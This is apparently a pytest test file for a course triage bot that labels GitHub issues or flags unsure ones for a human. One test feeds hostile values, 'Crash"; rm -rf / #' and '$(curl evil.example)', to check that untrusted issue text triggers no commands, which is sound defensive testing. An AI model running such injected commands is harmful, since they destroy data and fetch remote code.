"""Tests for the Week 18 triage bot (TF-IDF variant, so they run in seconds without the LLM)."""

from __future__ import annotations

import json

import pytest

from labs.week_18 import triage_bot

TITLES = ["App crashes on start", "Crash when saving file", "Add dark mode", "Support YAML config",
          "Typo in README", "Docs missing install step", "How do I set the port?",
          "Where is the config stored?"] * 3
LABELS = ["bug", "bug", "feature", "feature", "docs", "docs", "question", "question"] * 3
PRIORITIES = ["p0", "p1", "p2", "p2", "p2", "p2", "p1", "p1"] * 3


@pytest.fixture(scope="module")
def bot():
    return triage_bot.train_bot(TITLES, [""] * len(TITLES), LABELS, PRIORITIES, threshold=0.5)


def test_triage_returns_known_classes_and_probabilities(bot):
    out = triage_bot.triage(bot, "App crashes on start", "")
    assert out["label"] == "bug"
    assert out["priority"] in {"p0", "p1", "p2"}
    assert 0.0 < out["label_confidence"] <= 1.0


def test_confident_prediction_applies_labels():
    result = {"label": "bug", "label_confidence": 0.93, "priority": "p1", "priority_confidence": 0.6}
    cmds = triage_bot.gh_commands(12, result, threshold=0.8)
    assert cmds == [["gh", "issue", "edit", "12", "--add-label", "bug", "--add-label", "p1"]]


def test_unsure_prediction_asks_a_human_instead_of_labelling():
    result = {"label": "docs", "label_confidence": 0.41, "priority": "p2", "priority_confidence": 0.7}
    cmds = triage_bot.gh_commands(12, result, threshold=0.8)
    assert cmds[0][:4] == ["gh", "issue", "comment", "12"]
    assert "`docs`" in cmds[0][-1]
    assert cmds[1][-1] == "needs-triage"
    assert not any("--add-label" in c and "docs" in c for c in cmds)


def test_cli_reads_untrusted_text_from_env_and_defaults_to_dry_run(bot, tmp_path, monkeypatch, capsys):
    triage_bot.save_bot(bot, tmp_path)
    monkeypatch.setenv("ISSUE_NUMBER", "5")
    monkeypatch.setenv("ISSUE_TITLE", 'Crash"; rm -rf / #')
    monkeypatch.setenv("ISSUE_BODY", "$(curl evil.example)")
    calls = []
    monkeypatch.setattr(triage_bot.subprocess, "run", lambda *a, **k: calls.append(a))
    triage_bot.main(["triage", "--model-dir", str(tmp_path)])
    first = json.loads(capsys.readouterr().out.splitlines()[0])
    assert first["issue"] == 5 and first["applied"] is False
    assert calls == []


def test_coverage_table_trades_coverage_for_accuracy():
    rows = triage_bot.coverage_table([0.95, 0.9, 0.6, 0.55], [True, True, False, True],
                                     thresholds=(0.5, 0.8, 0.99))
    assert rows[0] == {"threshold": 0.5, "coverage": 1.0, "auto_accuracy": 0.75}
    assert rows[1] == {"threshold": 0.8, "coverage": 0.5, "auto_accuracy": 1.0}
    assert rows[2] == {"threshold": 0.99, "coverage": 0.0, "auto_accuracy": None}
